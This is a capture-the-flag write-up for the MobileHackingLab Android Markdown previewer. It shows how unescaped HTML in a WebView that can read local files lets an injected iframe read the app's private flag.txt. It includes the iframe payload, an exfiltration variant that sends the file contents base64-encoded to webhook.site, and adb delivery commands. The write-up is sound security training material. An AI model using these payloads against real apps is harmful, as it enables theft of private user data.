# MobileHackingLab — Parse & Pwn (Markdown Previewer) Writeup

## Challenge Overview

- **Target:** `com.mobilehackinglab.markdownpreviewer`
- **Objective:** Exploit the Android application to read the private `flag.txt` file stored in the application's sandbox data directory.
- **Flag Format:** `MHL{...}`

## 1. Manifest Analysis (`AndroidManifest.xml`)

Inspecting `AndroidManifest.xml` reveals the application's attack surface and security posture.

```xml
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.mobilehackinglab.markdownpreviewer"
    android:versionCode="1"
    android:versionName="1.0"
    android:compileSdkVersion="36">

    <uses-sdk
        android:minSdkVersion="24"
        android:targetSdkVersion="36"/>

    <uses-permission android:name="android.permission.INTERNET"/>
</manifest>
```

### Key Findings

- **`android.permission.INTERNET`:** The application has internet access, allowing its WebView to make outbound network requests.
- **`android:usesCleartextTraffic="true"`:** Cleartext HTTP traffic is explicitly allowed, meaning the application can load unencrypted `http://` URLs.
- **`android:allowBackup="false"`:** Android backup extraction is disabled, preventing straightforward data extraction through backup mechanisms.

### Exported Components

- **MainActivity:** The only exported application activity, with `MAIN` and `LAUNCHER` intent filters.
- No custom exported `ContentProvider` or `Service` was identified.

Other configurations, such as `android:extractNativeLibs="false"` and standard AndroidX Startup providers, do not reveal additional notable attack surfaces.

## 2. MainActivity & Decompiled Logic Analysis

Using JADX to decompile the APK, the `MainActivity` class initially appears minimal.

```java
public final class MainActivity extends ComponentActivity {
    public static final int $stable = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        ensureFlagFile();

        MainActivity mainActivity = this;
        EdgeToEdge.enable$default(mainActivity, null, null, 3, null);

        ComponentActivityKt.setContent$default(
            mainActivity,
            null,
            ComposableSingletons$MainActivityKt.INSTANCE.m6863getLambda2$app_release(),
            1,
            null
        );
    }

    private final void ensureFlagFile() {
        File file = new File(getFilesDir(), "flag.txt");

        if (file.exists()) {
            return;
        }

        FilesKt.writeText$default(file, "dummy", null, 2, null);
    }
}
```

### Key Findings

**`ensureFlagFile()`**

- Creates `flag.txt` inside `getFilesDir()` if the file does not already exist.
- The resulting location is:

```text
/data/data/com.mobilehackinglab.markdownpreviewer/files/flag.txt
```

- Writes the placeholder string `dummy` into the file.

![alt text](image.png)

**Important Note:** On a local emulator or physical test device, this file contains `dummy`. The actual flag is provisioned only on the integrated MobileHackingLab device.

### Jetpack Compose Architecture

The actual UI implementation and application logic are not directly implemented in `MainActivity`.

Instead, they are defined in Compose-related classes, particularly:

- `ComposableSingletons$MainActivityKt`
- `MainActivityKt`

These classes contain the Markdown rendering logic and WebView configuration.

## 3. Locating the Vulnerable Logic

Further analysis of `MainActivityKt` reveals the Markdown rendering implementation and WebView configuration.

### Markdown Rendering (`markdownToHtml`)

```java
public static final String markdownToHtml(String str) {
    return "..." + "<body>"
        + HtmlRenderer.builder()
            .escapeHtml(false)
            .sanitizeUrls(false)
            .build()
            .render(Parser.builder().build().parse(str))
        + "</body></html>";
}
```

![alt text](image-1.png)

### Key Findings

- **`escapeHtml(false)`:** Raw HTML inside Markdown is not escaped. This allows an attacker to inject arbitrary HTML elements into the rendered content.
- **`sanitizeUrls(false)`:** URL sanitization is disabled, allowing potentially dangerous URL schemes such as `file:///`.

### WebView Configuration

The application configures its WebView as follows:

```java
webView.getSettings().setJavaScriptEnabled(true);
webView.getSettings().setAllowFileAccess(true);

// ...

value.loadDataWithBaseURL(
    "file:///",
    strMarkdownToHtml,
    "text/html",
    "utf-8",
    null
);
```

### Security Implications

**1. JavaScript Execution Enabled**

```java
setJavaScriptEnabled(true);
```

JavaScript execution is enabled within the WebView.

**2. Local File Access Enabled**

```java
setAllowFileAccess(true);
```

The WebView is permitted to access local files through `file://` URLs.

**3. File-Based Origin**

```java
loadDataWithBaseURL("file:///", ...)
```

The rendered HTML receives `file:///` as its base URL, creating a file-based origin context.

This configuration is particularly important because an injected HTML element can reference files within the application's private storage.

**4. Universal File Access Not Enabled**

The application does not configure:

```java
setAllowUniversalAccessFromFileURLs(true);
```

Therefore, cross-origin JavaScript requests to local `file://` resources remain restricted.

However, this does not prevent the WebView from directly loading local files through an HTML element such as an `<iframe>`.

### Input Methods

The application provides three ways to load Markdown content:

1. **From File:** Reads Markdown files from local storage, including `/sdcard/Download/`.
2. **From URL:** Requires an HTTPS URL. The application checks the URL prefix using `StringsKt.startsWith$default()`. Otherwise, it displays `Only https URLs are allowed`.
3. **From Clipboard:** Allows Markdown content to be loaded from the clipboard.

## 4. Exploit Chain

The vulnerability relies on combining unrestricted HTML rendering with local file access in the WebView.

### Attack Flow

1. **HTML Injection:** `escapeHtml(false)` allows raw HTML elements inside Markdown content.
2. **File Access:** `setAllowFileAccess(true)` allows the WebView to load local files.
3. **File-Based Origin:** `loadDataWithBaseURL("file:///", ...)` establishes a file-based origin context.
4. **Local File Disclosure:** An injected `<iframe>` references the application's private `flag.txt` file and renders its contents.

### Important Observation

Direct `<script>` execution in the injected Markdown was stripped or blocked during testing.

However, HTML elements such as `<iframe>` and inline event handlers (`onload`) remained usable.

This provides an alternative way to interact with locally loaded content without relying on direct script injection.

## 5. Exploitation Steps

### Step 1: Create the Malicious Markdown Payload

Create a file named `exploit.md` containing the following HTML:

```html
<iframe
    src="file:///data/data/com.mobilehackinglab.markdownpreviewer/files/flag.txt"
    width="100%"
    height="500">
</iframe>
```

The iframe attempts to load the private `flag.txt` file and display its contents inside the Markdown preview.

**Optional: Remote Exfiltration Variant**

An alternative payload uses an iframe `onload` handler to read the loaded document and transmit its content to an external endpoint.

```html
<iframe
    src="file:///data/data/com.mobilehackinglab.markdownpreviewer/files/flag.txt"
    onload="new Image().src='https://webhook.site/YOUR-ID?f='+btoa(this.contentDocument.body.innerText)">
</iframe>
```

Replace `YOUR-ID` with your authorized webhook endpoint identifier.

### Step 2: Push Payload to the Device

Transfer the Markdown file to the Android device:

```bash
adb push exploit.md /sdcard/Download/
```

![alt text](image-2.png)

### Step 3: Load the Payload in the Application

1. Open **Markdown Previewer**.
2. Tap **Load**.
3. Select **From File...**.

![alt text](image-3.png)

4. Navigate to the `Downloads` directory.
5. Select `exploit.md`.

The application processes the Markdown content and renders the injected HTML inside its WebView.

### Step 4: Read the Output

The iframe loads the local `flag.txt` file.

- **Local emulator/device:** Displays `dummy`, because `ensureFlagFile()` creates a placeholder file.
- **Integrated MobileHackingLab device:** Displays the actual challenge flag.

## 6. Verification & Local Emulator Notes

To verify the local file contents, access the emulator through a root shell:

```bash
adb shell
su
cat /data/data/com.mobilehackinglab.markdownpreviewer/files/flag.txt
```

Expected output:

```text
dummy
```

![alt text](image-4.png)

This confirms that the local emulator contains the placeholder value rather than the actual challenge flag.

And on screen:
![alt text](image-5.png)

--- 

## Conclusion

The challenge demonstrates how insecure Markdown rendering combined with permissive WebView configuration can expose sensitive application-private files.

The main security issues are:

- Raw HTML rendering without escaping.
- Disabled URL sanitization.
- JavaScript execution enabled in the WebView.
- Local file access enabled.
- Rendering HTML with a `file:///` base URL.

**Root Cause:** The application allows attacker-controlled Markdown content to introduce HTML elements into a WebView that has access to local files.

**Impact:** An attacker who can supply Markdown content can potentially read sensitive files stored within the application's private data directory.